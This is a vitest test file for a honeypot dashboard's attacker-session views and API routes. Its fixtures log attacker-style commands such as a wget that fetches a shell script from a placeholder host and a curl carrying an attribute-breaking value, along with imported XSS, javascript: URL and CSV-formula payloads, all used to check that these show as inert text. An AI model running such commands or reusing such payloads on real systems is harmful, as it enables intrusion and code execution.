// @vitest-environment jsdom
import { NextRequest } from "next/server"
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react"
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest"
import { SidebarProvider } from "@/components/ui/sidebar"
import { TooltipProvider } from "@/components/ui/tooltip"
import { parseThreadFilter, threadParams, type AttackerRow, type DriverCounts, type SessionRow } from "@/lib/threads/types"
import type { GideonEvent } from "@/lib/types"
import { ATTR_BREAK, BINARY, BINARY_SHOWN, CSV_FORMULA, JS_URL, SCRIPT, assertNoLiveMarkup } from "./payloads"
import { A, analysis, B, canary, ev, http, iso, MIN, newestFirst, SHA } from "./thread-events"

// The /sessions page on top of the real API routes, over events given here.
const log = vi.hoisted(() => ({ events: [] as unknown[], derived: new Map<string, unknown>(), loki: "" }))
vi.mock("@/lib/server/events", async (original) => ({
  ...(await original<typeof import("@/lib/server/events")>()),
  derivedFromEvents: log.derived,
  loadEvents: async () => ({ events: log.events, source: "log", file: "x" }),
}))
vi.mock("@/lib/server/geo", async (original) => ({ ...(await original<typeof import("@/lib/server/geo")>()), loadGeo: async () => null }))
vi.mock("@/lib/server/loki", async (original) => {
  const real = await original<typeof import("@/lib/server/loki")>()
  return { ...real, get LOKI_URL() { return log.loki } }
})
vi.mock("@/lib/server/config", async (original) => {
  const real = await original<typeof import("@/lib/server/config")>()
  return { ...real, readService: async (file: string) => (file === "web.yaml" ? { file, enabled: true, raw: "", config: { description: "Web decoy" } } : null) }
})

const nav = vi.hoisted(() => ({ search: "", went: [] as string[] }))
vi.mock("next/navigation", () => ({
  useSearchParams: () => new URLSearchParams(nav.search),
  usePathname: () => "/sessions",
  useRouter: () => ({ push: (u: string) => nav.went.push(u), replace: (u: string) => nav.went.push(u), refresh: () => {}, prefetch: () => {} }),
}))

import { GET as attackers } from "@/app/api/threads/route"
import { GET as attacker } from "@/app/api/threads/attacker/route"
import { GET as drivers } from "@/app/api/threads/drivers/route"
import { GET as events } from "@/app/api/threads/events/route"
import { GET as related } from "@/app/api/threads/related/route"
import { GET as session } from "@/app/api/insights/session/route"

const ROUTES: Record<string, (req: NextRequest) => Response | Promise<Response>> = {
  "/api/threads": attackers,
  "/api/threads/attacker": attacker,
  "/api/threads/drivers": drivers,
  "/api/threads/events": events,
  "/api/threads/related": related,
  "/api/insights/session": session,
  "/api/config/services": () => Response.json({ services: [] }),
}
const get = (url: string) => {
  const req = new NextRequest(new URL(url, "http://localhost"))
  return ROUTES[req.nextUrl.pathname]?.(req) ?? Response.json({ error: "not found" }, { status: 404 })
}

const NOW = Date.now()
const at = (m: number) => iso(NOW - m * MIN)
const set = (...list: GideonEvent[]) => void (log.events = newestFirst(list))

// The first import compiles the page, which can take longer than a test may.
beforeAll(async () => void (await import("@/app/sessions/page")), 60_000)
beforeEach(() => {
  localStorage.setItem("lang", "en")
  Element.prototype.scrollIntoView ??= () => {}
  log.derived.clear()
  log.loki = ""
  nav.search = "range=all"
  nav.went = []
  vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => get(String(input))))
})
afterEach(() => {
  cleanup()
  vi.unstubAllGlobals()
})

async function open(search: string) {
  nav.search = search
  const { default: SessionsPage } = await import("@/app/sessions/page")
  return render(
    <TooltipProvider>
      <SidebarProvider>
        <SessionsPage />
      </SidebarProvider>
    </TooltipProvider>,
  )
}
const paths = () => [...document.querySelectorAll("a")].map((a) => new URL(a.href))
const marks = () => [...document.querySelectorAll<HTMLElement>("[data-slot=thread-mark]")]

const CHAIN = [
  ev({ ID: "s1", DateTime: at(50), Status: "Start" }),
  ev({ ID: "s1", DateTime: at(49), User: "root", Password: "example" }),
  ev({ ID: "s1", DateTime: at(48), Command: "uname -a" }),
  ev({ ID: "s1", DateTime: at(47), Command: "wget http://192.0.2.9/x.sh", ArtifactURLs: ["http://192.0.2.9/x.sh"] }),
  ev({ ID: "s1", DateTime: at(46), Status: "End" }),
  analysis({ ID: "s1", DateTime: at(45) }),
  canary({ Protocol: "HTTP", Description: "Web decoy", ID: "h1", DateTime: at(20) }),
]

describe("the list", () => {
  it("ranks attackers and links each to its thread", async () => {
    set(...CHAIN, http({ SourceIp: B, DateTime: at(5) }))
    await open("range=all&stage=connect")
    await screen.findByText(A)
    const rows = within(screen.getByRole("table")).getAllByRole("row").slice(1)
    expect(rows.map((r) => (r.textContent!.includes(A) ? A : B))).toEqual([A, B])
    const link = paths().find((u) => u.searchParams.get("ip") === A)!
    expect(link.pathname).toBe("/sessions")
    expect(link.searchParams.get("stage")).toBeNull()
    expect(screen.getByText("2 attacker(s)")).toBeTruthy()
  })

  it("sorts by a column and filters through the URL", async () => {
    set(...CHAIN)
    await open("range=all")
    await screen.findByText(A)
    fireEvent.click(screen.getByRole("button", { name: /^Commands/ }))
    fireEvent.click(screen.getByRole("button", { name: "Has upload" }))
    expect(nav.went.map((u) => new URL(u, "http://localhost").search)).toEqual(["?range=all&sort=commands&dir=desc", "?range=all&upload=1"])
  })

  describe("by driver", () => {
    const judged = (ID: string, m: number, Automation?: object, SourceIp = A, more: object = {}) => [
      ev({ ID, SourceIp, DateTime: at(m), Command: "id" }),
      analysis({ ID, SourceIp, DateTime: at(m - 1), Analysis: { Status: "ok", Provider: "none", ...(Automation && { Automation }), ...more } }),
    ]
    const counts = async (q: string) => ((await (await get(`/api/threads/drivers?range=all&view=sessions&${q}`)).json()) as DriverCounts).counts
    const badge = (id: string) => document.querySelector<HTMLElement>(`[data-slot=driver-badge][data-driver=${id}]`)!
    const ids = async (q: string) => ((await (await get(`/api/threads?range=all&view=sessions&${q}`)).json()) as { items: { id: string }[] }).items.map((i) => i.id)
    beforeEach(() => set(
      ...judged("bot", 50, { Driver: "script", Confidence: 0.9 }),
      ...judged("agent", 40, { Driver: "llm_agent", Confidence: 0.6, Reasons: [SCRIPT] }),
      ...judged("person", 30, { Driver: "human", Confidence: 0.4 }, B),
      ...judged("other", 20, { Driver: SCRIPT, Confidence: 0.8 }, B),
      ...judged("old", 10, undefined, B),
    ))

    it("filters, also by least confidence, and sorts", async () => {
      expect(await ids("driver=llm_agent")).toEqual(["agent"])
      expect((await ids("driver=unknown")).sort()).toEqual(["old", "other"])
      expect((await ids("driver=script,human")).sort()).toEqual(["bot", "person"])
      expect((await ids("confidence=60")).sort()).toEqual(["agent", "bot", "other"])
      expect((await ids("confidence=61")).sort()).toEqual(["bot", "other"])
      expect(await ids("driver=script&confidence=75")).toEqual(["bot"])
      expect(await ids("driver=human&confidence=75")).toEqual([])
      expect(await ids("driver=nobody&confidence=high")).toHaveLength(5) // not a value: no filter
      expect(await ids("confidence=101")).toHaveLength(5)
      expect(await ids("sort=driver&dir=desc")).toEqual(["agent", "person", "bot", "other", "old"])
      expect(await ids("sort=driver&dir=asc")).toEqual(["old", "other", "bot", "person", "agent"])
      // Without a confidence: last in both directions.
      expect(await ids("sort=confidence&dir=desc")).toEqual(["bot", "other", "agent", "person", "old"])
      expect(await ids("sort=confidence&dir=asc")).toEqual(["person", "agent", "other", "bot", "old"])
      expect((await ids("sort=sophistication&dir=desc")).slice(0, 2)).toEqual(["agent", "person"])
    })

    it("counts what each choice would leave, whichever driver is chosen", async () => {
      const all = { llm_agent: 1, human: 1, script: 1, unknown: 2 }
      expect(await counts("")).toEqual(all)
      expect(await counts("driver=script")).toEqual(all)
      expect(await counts("confidence=60")).toEqual({ llm_agent: 1, human: 0, script: 1, unknown: 1 })
      expect(await counts(`ip=${B}`)).toEqual({ llm_agent: 0, human: 1, script: 0, unknown: 2 })
      for (const d of ["llm_agent", "human", "script", "unknown"] as const) expect(await ids(`driver=${d}`)).toHaveLength(all[d])
      log.loki = "http://127.0.0.1:1"
      expect(await (await get("/api/threads/drivers?range=all")).json()).toEqual({ unavailable: "loki" })
    })

    it("counts the same for a service's file name as for its description", async () => {
      const web = { Protocol: "HTTP", Description: "Web decoy" }
      set(
        ...judged("bot", 50, { Driver: "script", Confidence: 0.9 }).map((e) => ({ ...e, ...web })),
        ...judged("agent", 40, { Driver: "llm_agent", Confidence: 0.6 }, B).map((e) => ({ ...e, ...web })),
        ...judged("person", 30, { Driver: "human", Confidence: 0.4 }),
      )
      const web1 = { llm_agent: 1, human: 0, script: 1, unknown: 0 }
      expect(await counts("service=Web%20decoy")).toEqual(web1)
      expect(await counts("service=web.yaml")).toEqual(web1)
      expect(await counts("service=other.yaml")).toEqual({ llm_agent: 0, human: 0, script: 0, unknown: 0 })
    })

    it("reads its filters back from the URL it writes", () => {
      const f = parseThreadFilter(new URLSearchParams("range=all&driver=unknown,llm_agent,llm_agent,nobody&confidence=55&tactic=TA0002"))
      expect([f.drivers, f.confidence]).toEqual([["llm_agent", "unknown"], 55])
      expect(parseThreadFilter(threadParams(f))).toEqual(f)
      for (const q of ["driver=&confidence=", "driver=nobody&confidence=0", "confidence=-5", "confidence=1e9"]) expect(parseThreadFilter(new URLSearchParams(q))).toMatchObject({ drivers: undefined, confidence: undefined })
    })

    it("prefers gideon's sophistication to the dashboard's own, for sorting and the attacker's highest too", async () => {
      set(
        ...judged("said", 50, undefined, A, { Sophistication: { Level: "high", Score: 0.804, Reasons: ["evasion", "single_command", "model_judgement", SCRIPT], Heuristic: true } }),
        ...judged("own", 40, { Driver: "human", Confidence: 0.9 }),
        ...judged("odd", 30, undefined, B, { Sophistication: { Level: "high", Score: 80, Reasons: ["evasion"] } }),
      )
      const rows = async (q: string) => ((await (await get(`/api/threads?range=all&${q}`)).json()) as { items: (SessionRow & AttackerRow)[] }).items
      const sessions = await rows("view=sessions&sort=sophistication&dir=desc")
      expect(sessions.map((r) => r.id)).toEqual(["said", "own", "odd"])
      expect(sessions[0].sophistication).toEqual({ level: "high", score: 80, source: "gideon", reasons: ["evasion", "single_command", "model_judgement", SCRIPT] })
      for (const r of sessions.slice(1)) {
        expect(r.sophistication).toMatchObject({ source: "dashboard", reasons: [] })
        expect(r.sophistication.score).toBeLessThan(80)
      }
      const attackers = await rows("sort=sophistication&dir=desc")
      expect(attackers.map((r) => [r.ip, r.sophistication.source])).toEqual([[A, "gideon"], [B, "dashboard"]])

      await open("range=all&view=sessions&sort=sophistication&dir=desc")
      const trigger = await screen.findByRole("button", { name: "Sophistication: High 80 / 100 (heuristic estimate)" })
      await act(async () => void fireEvent.click(trigger))
      const card = await waitFor(() => document.querySelector<HTMLElement>("[data-slot=skill-card]")!)
      for (const x of ["Sophistication: High 80 / 100", "from gideon", "Covered their tracks: ", SCRIPT, "Heuristic estimate, not evidence. Don't use it to block or attribute."]) expect(card.textContent).toContain(x)
      // Each known reason with its weight; an unknown one has none.
      expect([...card.querySelectorAll("li")].map((li) => li.querySelector("[data-slot=reason-points]")?.textContent)).toEqual(["(adds 25 points)", "(takes off 15 points)", "(adds 10 or takes off 15 points)", undefined])
      expect(nav.went).toEqual([]) // the row wasn't clicked
      expect(document.querySelectorAll("[data-slot=skill-badge][data-source=dashboard]")).toHaveLength(2)
      assertNoLiveMarkup(document.body)
    })

    it("filters with chips and a slider that waits until it is let go", async () => {
      await open("range=all&view=sessions&driver=human&confidence=20&tactic=TA0002")
      const bar = within(await screen.findByRole("region", { name: "Driver filter" }))
      await waitFor(() => expect(bar.getAllByRole("button").map((b) => b.textContent!.replace(/\s+/g, " ").trim())).toEqual(["Human 0", "Automated 0", "AI agent 0", "Unknown 0"]))
      expect(bar.getByRole("button", { name: /^Human/ }).getAttribute("aria-pressed")).toBe("true")
      fireEvent.click(bar.getByRole("button", { name: /^AI agent/ }))
      fireEvent.click(bar.getByRole("button", { name: /^Human/ }))
      const last = (i: number) => new URL(nav.went.at(i)!, "http://localhost").searchParams
      expect([last(-2).get("driver"), last(-1).get("driver"), last(-1).get("tactic"), last(-1).get("confidence")]).toEqual(["human,llm_agent", null, "TA0002", "20"])
      const slider = bar.getByRole<HTMLInputElement>("slider", { name: /^Minimum confidence/ })
      expect(slider.value).toBe("20")
      const before = nav.went.length
      fireEvent.change(slider, { target: { value: "60" } })
      expect(slider.getAttribute("aria-valuetext")).toBe("at least 60%")
      expect(nav.went).toHaveLength(before)
      fireEvent.pointerUp(slider)
      expect(last(-1).get("confidence")).toBe("60")
      fireEvent.change(slider, { target: { value: "0" } })
      fireEvent.keyUp(slider)
      expect(last(-1).get("confidence")).toBeNull()
    })

    it("shows the driver, the score and what they are not for", async () => {
      await open("range=all&view=sessions&sort=driver&dir=desc")
      const table = within(await screen.findByRole("table"))
      await waitFor(() => expect(document.querySelectorAll("[data-slot=driver-badge]")).toHaveLength(5))
      const rows = table.getAllByRole("row").slice(1)
      expect(rows[0].textContent).toContain("AI agent60%")
      expect(rows[3].textContent).toContain(`${SCRIPT}80%`)
      expect(rows[4].textContent).toContain("Unknown")
      expect(new Set([...document.querySelectorAll("[data-slot=driver-badge] svg")].map((s) => s.getAttribute("data-icon-for")))).toEqual(new Set(["llm_agent", "human", "script", "unknown"]))
      const openCard = async (id: string) => {
        await act(async () => void fireEvent.click(badge(id).closest("button")!))
        return waitFor(() => document.querySelector<HTMLElement>("[data-slot=driver-card]")!)
      }
      const card = await openCard("llm_agent")
      for (const x of ["AI agent 60%", "Heuristic estimate · from gideon", SCRIPT, "Don't use it to block or attribute."]) expect(card.textContent).toContain(x)
      expect(card.querySelector("[data-slot=reason-points]")).toBeNull()
      expect(badge("llm_agent").closest("button")!.getAttribute("aria-label")).toBe("AI agent 60% (heuristic estimate)")
      assertNoLiveMarkup(document.body)
      cleanup()
      await open("range=all&view=sessions&driver=unknown&sort=driver&dir=asc")
      await waitFor(() => expect(document.querySelectorAll("[data-slot=driver-badge]")).toHaveLength(2))
      const own = await openCard("unknown")
      for (const x of ["dashboard estimate (gideon gave none)", "Not enough signs."]) expect(own.textContent).toContain(x)
      expect(screen.getByRole("note").textContent).toBe("Driver and sophistication are heuristics for sorting: not evidence, and not for blocking.")
      fireEvent.click(screen.getByRole("button", { name: "How is sophistication calculated?" }))
      expect((await screen.findByText("Different ATT&CK techniques")).closest("tr")!.textContent).toContain("25")
      fireEvent.click(within(document.querySelector<HTMLElement>("thead")!).getByRole("button", { name: /^Sophistication/ }))
      expect(nav.went.at(-1)).toContain("sort=sophistication&dir=desc")
      assertNoLiveMarkup(document.body)
    })

    it("gives an attacker the most notable driver, and drops the filters in the thread", async () => {
      await open("range=all&driver=llm_agent&confidence=50")
      await screen.findByText(A)
      expect(document.querySelectorAll("[data-slot=driver-badge]")).toHaveLength(1)
      const link = paths().find((u) => u.searchParams.get("ip") === A)!
      expect([link.searchParams.get("driver"), link.searchParams.get("confidence")]).toEqual([null, null])
      fireEvent.click(screen.getByRole("button", { name: "Clear all filters" }))
      expect(nav.went.at(-1)).toBe("/sessions?range=all")
    })

    it("says that an analysis without a summary came from rules alone, and shows its timing", async () => {
      const RULES = "Analysed by rules only, without a language model"
      const Analysis = { Status: "ok", Provider: "none", Automation: { Driver: "script", Confidence: 0.9, Reasons: ["rapid_input"] }, Sophistication: { Level: "low", Score: 0.12, Reasons: ["single_command"] }, Timing: { Commands: 3, GapMedianMs: 1000, GapP90Ms: 1200, GapStdDevMs: 100, GapMinMs: 900, GapMaxMs: 1200 } }
      set(ev({ ID: "bot", DateTime: at(9), Command: "id" }), analysis({ ID: "bot", DateTime: at(8), Analysis }))
      await open(`range=all&ip=${A}`)
      const verdict = await screen.findByText(RULES, {}, { timeout: 5000 })
      await act(async () => void fireEvent.click(verdict))
      const dialog = await screen.findByRole("dialog")
      await waitFor(() => expect(dialog.querySelector("[data-slot=analysis]")).toBeTruthy(), { timeout: 5000 })
      const text = dialog.querySelector("[data-slot=analysis]")!.textContent!
      for (const x of [RULES, "Automated90%", "Heuristic estimate · from gideon", "SophisticationLow 12", "A single command: ", "Very fast input: Commands arrive faster than a person types.", "shortest 0.9 s, longest 1.2 s"]) expect(text).toContain(x)
      for (const x of ["Written by a language model", "unavailable", "GapMedianMs"]) expect(text).not.toContain(x)
    })

    it("has the badges in the session replay too", async () => {
      await open("range=all&view=sessions&driver=human")
      const replay = await screen.findByTitle("Session replay", {}, { timeout: 5000 })
      await act(async () => void fireEvent.click(replay))
      const dialog = await screen.findByRole("dialog")
      await waitFor(() => expect(dialog.querySelector("[data-slot=driver-badge]")).toBeTruthy(), { timeout: 5000 })
      expect(dialog.querySelector("[data-slot=driver-badge]")!.textContent).toBe("Human40%")
      expect(dialog.querySelector("[data-slot=skill-badge]")!.getAttribute("data-source")).toBe("dashboard")
      expect(dialog.textContent).toContain("(heuristic estimate)")
    })
  })

  it.each(["range=all", `range=all&ip=${A}`])("says with Loki that it needs the log file (%s)", async (search) => {
    log.loki = "http://127.0.0.1:1"
    await open(search)
    await screen.findByText("Available with the log-file source")
    expect(document.querySelector("[data-slot=thread-session]")).toBeNull()
  })
})

describe("an attacker's thread", () => {
  it("opens from ?ip= with one lane per service and a named marker per stage", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().length).toBeGreaterThan(0))
    expect(screen.getByRole("heading", { name: A })).toBeTruthy()
    const lane = (name: string) => within(screen.getByRole("group", { name }))
    expect(within(screen.getByRole("group", { name: "SSH decoy" })).getAllByRole("button").length).toBeGreaterThan(4)
    expect(lane("Web decoy").getByRole("button", { name: /^Canary triggered/ })).toBeTruthy()
    for (const m of marks()) expect(m.getAttribute("aria-label")).toMatch(/ · .+ · ×\d/)
  })

  it("opens the event behind a marker, with a way back to the thread", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().some((m) => m.dataset.stage === "upload")).toBe(true))
    await act(async () => void fireEvent.click(marks().find((m) => m.dataset.stage === "upload")!))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("Event details"))
    expect(dialog.textContent).toContain("wget http://192.0.2.9/x.sh")
    expect(paths().every((u) => u.origin === location.origin)).toBe(true)
    await act(async () => void fireEvent.click(within(dialog).getByRole("button", { name: "Open attacker thread" })))
    expect(new URL(nav.went.at(-1)!, "http://localhost").searchParams.get("ip")).toBe(A)
  })

  it("replays an inferred web session", async () => {
    set(http({ DateTime: at(9), RequestURI: "/first" }), http({ DateTime: at(8), RequestURI: "/second" }))
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(document.querySelector("[data-slot=thread-session]")).toBeTruthy())
    await act(async () => void fireEvent.click(document.querySelector("[data-slot=thread-session]")!))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("/second"))
    expect(dialog.textContent).toContain("/first")
    const thread = paths().filter((u) => u.pathname === "/sessions" && dialog.textContent!.includes("Open attacker thread"))
    expect(thread.map((u) => u.searchParams.get("ip"))).toContain(A)
  })

  it("shows the session ID of a web session the log names", async () => {
    set(http({ DateTime: at(90), RequestURI: "/first", SessionID: "0123456789abcdef" }), http({ DateTime: at(8), RequestURI: "/second", SessionID: "0123456789abcdef" }))
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(document.querySelectorAll("[data-slot=thread-session]")).toHaveLength(1))
    await act(async () => void fireEvent.click(document.querySelector("[data-slot=thread-session]")!))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("Session ID: 0123456789abcdef"))
    expect(dialog.textContent).toContain("/first")
    expect(document.body.textContent).not.toContain("Put together by time")
  })

  it("links a login to its shell, each opening its own session", async () => {
    set(
      ev({ ID: "login", DateTime: iso(NOW - 9 * MIN), Status: "Stateless", User: SCRIPT, Password: "example" }),
      ev({ ID: "shell", SessionID: SCRIPT, DateTime: iso(NOW - 9 * MIN + 2000), Status: "Start", User: SCRIPT }),
      ev({ ID: "shell", SessionID: SCRIPT, DateTime: at(8), User: SCRIPT, Command: "uname -a" }),
    )
    await open(`range=all&ip=${A}`)
    await screen.findByText("Login → shell")
    const [link, ...rest] = document.querySelectorAll<HTMLElement>("[data-slot=login-link]")
    expect(rest).toEqual([])
    expect(link.textContent).toContain(SCRIPT)
    expect(document.querySelectorAll("[data-slot=thread-session]")).toHaveLength(2)
    assertNoLiveMarkup(document.body)
    await act(async () => void fireEvent.click(within(link).getByRole("button", { name: /^shell/ })))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("uname -a"))
    assertNoLiveMarkup(document.body)
  })

  it("has no login panel without a link", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().length).toBeGreaterThan(0))
    expect(screen.queryByText("Login → shell")).toBeNull()
  })

  it("says so when the IP has no events", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${B}`)
    await waitFor(() => expect(document.body.textContent).toContain(B))
    expect(document.querySelector("[data-slot=thread-session]")).toBeNull()
  })

  it("shows hostile values as text, with no links out", async () => {
    const e = { Description: SCRIPT, User: ATTR_BREAK, Password: CSV_FORMULA, Client: SCRIPT }
    set(
      ev({ ...e, ID: "x", DateTime: at(9), Status: "Start" }),
      ev({ ...e, ID: "x", DateTime: at(8), Command: `wget ${JS_URL}; ${BINARY}` }),
      ev({ ...e, ID: "x", DateTime: at(7), Command: `curl http://192.0.2.9/${ATTR_BREAK}`, ArtifactURLs: [`http://192.0.2.9/${ATTR_BREAK}`, JS_URL] }),
      ev({ ...e, ID: "x", DateTime: at(6), Artifact: { SHA256: SHA, Size: 10, MimeType: SCRIPT, Source: ATTR_BREAK } }),
      analysis({ ID: "x", DateTime: at(5), Description: SCRIPT, Analysis: { Status: "ok", Summary: SCRIPT, Risk: "high", RelatedIDs: [] } }),
      http({ Description: ATTR_BREAK, DateTime: at(4), RequestURI: JS_URL, UserAgent: SCRIPT }),
      http({ SourceIp: B, DateTime: at(3), UserAgent: SCRIPT }),
    )
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().length).toBeGreaterThan(0))
    await waitFor(() => expect(document.body.textContent).toContain(BINARY_SHOWN))
    await waitFor(() => expect(document.body.textContent).toContain(ATTR_BREAK))
    await waitFor(() => expect(document.body.textContent).toContain(B)) // shares the User-Agent
    const text = document.body.textContent!
    for (const p of [SCRIPT, ATTR_BREAK, JS_URL, CSV_FORMULA]) expect(text).toContain(p)
    assertNoLiveMarkup(document.body)
    expect(paths().length).toBeGreaterThan(0)
    for (const u of paths()) {
      expect(u.origin).toBe(location.origin)
      expect(["/sessions", "/artifacts", "/events"]).toContain(u.pathname)
    }
  })
})

describe("the API", () => {
  it.each(["attacker", "events", "related"])("/api/threads/%s wants an IP", async (name) => {
    expect((await get(`/api/threads/${name}?range=all`)).status).toBe(400)
  })

  it.each(["/api/threads?range=all", `/api/threads/attacker?ip=${A}`, `/api/threads/events?ip=${A}`, `/api/threads/related?ip=${A}`])("%s says it is unavailable with Loki", async (url) => {
    log.loki = "http://127.0.0.1:1"
    expect(await (await get(url)).json()).toEqual({ unavailable: "loki" })
  })

  it("pages through attackers without repeats", async () => {
    set(...Array.from({ length: 25 }, (_, i) => ev({ ID: `s${i}`, SourceIp: `192.0.2.${i + 1}`, DateTime: at(i) })))
    const seen: string[] = []
    let cursor: string | null = ""
    while (cursor !== null) {
      const page: { items: { ip: string }[]; nextCursor: string | null } = await (await get(`/api/threads?range=all&pageSize=10&cursor=${cursor}`)).json()
      expect(page.items.length).toBeLessThanOrEqual(10)
      seen.push(...page.items.map((i) => i.ip))
      cursor = page.nextCursor
    }
    expect(seen).toHaveLength(25)
    expect(new Set(seen).size).toBe(25)
  })
})
